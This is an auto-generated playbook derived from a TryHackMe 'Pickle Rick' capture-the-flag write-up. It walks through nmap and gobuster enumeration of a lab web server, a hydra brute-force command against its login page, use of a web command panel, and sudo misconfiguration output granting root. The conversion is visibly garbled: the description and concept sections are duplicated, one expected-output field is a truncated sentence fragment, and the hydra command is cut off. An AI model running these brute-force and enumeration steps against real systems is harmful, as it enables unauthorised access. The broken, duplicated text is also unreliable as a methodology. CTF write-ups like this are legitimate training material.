# Pickle Rick

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-558F22765E07ECDD`
> Repository: xnomas/TryHackMe-Writeups
> Original path: PickleRick/README.md
> Source: https://github.com/xnomas/TryHackMe-Writeups/blob/32b0e52657a746cd5ceeb229f0b1c4faa27e68b1/PickleRick/README.md
> License: GPL
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `general`
**Platform:** Unknown
**Difficulty:** 

## Description

nmap -sC -sV -oN nmap.txt -vv -p- {target_ip} sC -> default scripts sV -> tell us the versions of running services oN nmap.txt -> write the ouput into a file called 'nmap.txt' vv -> set verbosity to level 2 p- -> scan all ports

## Concept

nmap -sC -sV -oN nmap.txt -vv -p- {target_ip} sC -> default scripts sV -> tell us the versions of running services oN nmap.txt -> write the ouput into a file called 'nmap.txt' vv -> set verbosity to level 2 p- -> scan all ports

## Objective

Reproduce the documented solution for Pickle Rick and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Open Ports
- Web enumeration
- Dirbuster results
- What is the first ingredient Rick needs?

## Tools

nmap, gobuster, burpsuite, netcat, python, file, hydra

## Phases

### analysis: Open Ports

80 meaning an http server and 22 which is ssh

**Expected:** PORT   STATE SERVICE REASON         VERSION
22/tcp open  ssh     syn-ack ttl 63 OpenSSH 7.2p2 Ubuntu 4ubuntu2.6 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
|   2048 d2:12:ce:df:f7:9a:2b:9e:97:7d:c1:39:e4:3c:df:48 (RSA)
| ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABAQC4foPbmOjfcIrXu3IJCBFcHjm0rHko8N1WsXQLum5p740xUrBgcL8tfW1HY9hkyuK+jcUX5YLSUVFvNDnMFYwD4trWdieY+XvKFQg+OApJBE3THPkiXhkU8FfiubEsQ8UD7gEEHZsxjKL8PMrsCQIxpY+r7ClLFT3KPry82IaZC4Iecq6SZLXJUCi84ZzMBV0+zrV3QH+5U3ywVmBGu9fJiEbBoHaOm51/vhNx7451U6Socojjr2md3kr1VnPYmHiECg/D7P9NG9p+UD4ZmGdjkPSxYOLVb9qW7VKh/QPro/8TKz3Xgsz2cM0VwOIwKy2LvfbkPvXjW002pPcTLGGp
|   256 1e:83:24:55:dc:41:c3:14:08:0d:f8:2b:ab:40:bf:0e (ECDSA)
| ecdsa-sha2-nistp256 AAAAE2VjZHNhLXNoYTItbmlzdHAyNTYAAAAIbmlzdHAyNTYAAABBBFHxx3PVd2BRCPBf2gOQtxGB8qjtct/augcA5gsxgoM9wm+rufC0o5/8TWrcZIwxYOhuVwGzGqhOTDo2Rso3oZk=
|   256 ff:20:ec:03:c6:82:02:7b:1f:5a:cd:fb:65:5c:ee:e7 (ED25519)
|_ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIMVagIW9FgwDEjyxoefbfWBpRdA3e2hkmGs/1PAplz0M
80/tcp open  http

### enumeration: Web enumeration

Using my tool webctf, we can see that the page has a username in the comments! gobuster dir -u http://{target_ip}/ -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt -t 25 running gobuster like this didnt get me much, so I ran dirbuster. Looked for extensions .php .js .txt .py

**Expected:** webctf http://{target_ip}/ --comments

=============
COMMENTS
=============

[+] 1 :  

    Note to self, remember username!

    Username: R1ckRul3s

### analysis: Dirbuster results

Only the interesting stuff We get a login page, so time for some burp. When sending a login request, the following parameters are sent to the server username=R1ckRul3s&password=<REDACTED_SECRET> This screams hydra to me. hydra -l R1ckRul3s -P /usr/share/wordlists/rockyou.txt http://{target_ip} http-post-form/login.php:username=^USER^&password=<REDACTED_SECRET> username or password." -V -f -t 15 Since this wasn't returning anything for quite sometime I looked at robots.txt Could this be a p

```bash
/login.php
/portal.php
/robots.txt
```

**Expected:** returning anything for quite sometime I looked at robots.

### analysis: What is the first ingredient Rick needs?

We have entered into /portal.php what could we do here? The welcome page has a command panel, lets try and use it! Before that, I quickly checked out the source code, found an interesting comment

Documented artifact:
Vm1wR1UxTnRWa2RUV0d4VFlrZFNjRlV3V2t0alJsWnlWbXQwVkUxV1duaFZNakExVkcxS1NHVkliRmhoTVhCb1ZsWmFWMVpWTVVWaGVqQT0==

### analysis: What is the first ingredient Rick needs? (command 2)

We have entered into /portal.php what could we do here? The welcome page has a command panel, lets try and use it! Before that, I quickly checked out the source code, found an interesting comment

Documented artifact:
Sup3rS3cretPickl3Ingred.txt
assets
clue.txt
denied.php
index.html
login.php
portal.php
robots.txt

### analysis: Whats the final ingredient Rick needs?

Now, how can we escelate to the root user and find our last ingredient? running sudo -l to see what we can do as sudo.... well We can do anything. So lets try sudo -la /root/ Output:

Documented artifact:
.
..
.bashrc
.profile
.ssh
3rd.txt
snap

**Expected:** User www-data may run the following commands on ip-10-10-238-28.eu-west-1.compute.internal:
    (ALL) NOPASSWD: ALL

## Source

- Repository: `xnomas/TryHackMe-Writeups`
- Path: `PickleRick/README.md`
- Commit: `32b0e52657a746cd5ceeb229f0b1c4faa27e68b1`
- URL: https://github.com/xnomas/TryHackMe-Writeups/blob/32b0e52657a746cd5ceeb229f0b1c4faa27e68b1/PickleRick/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
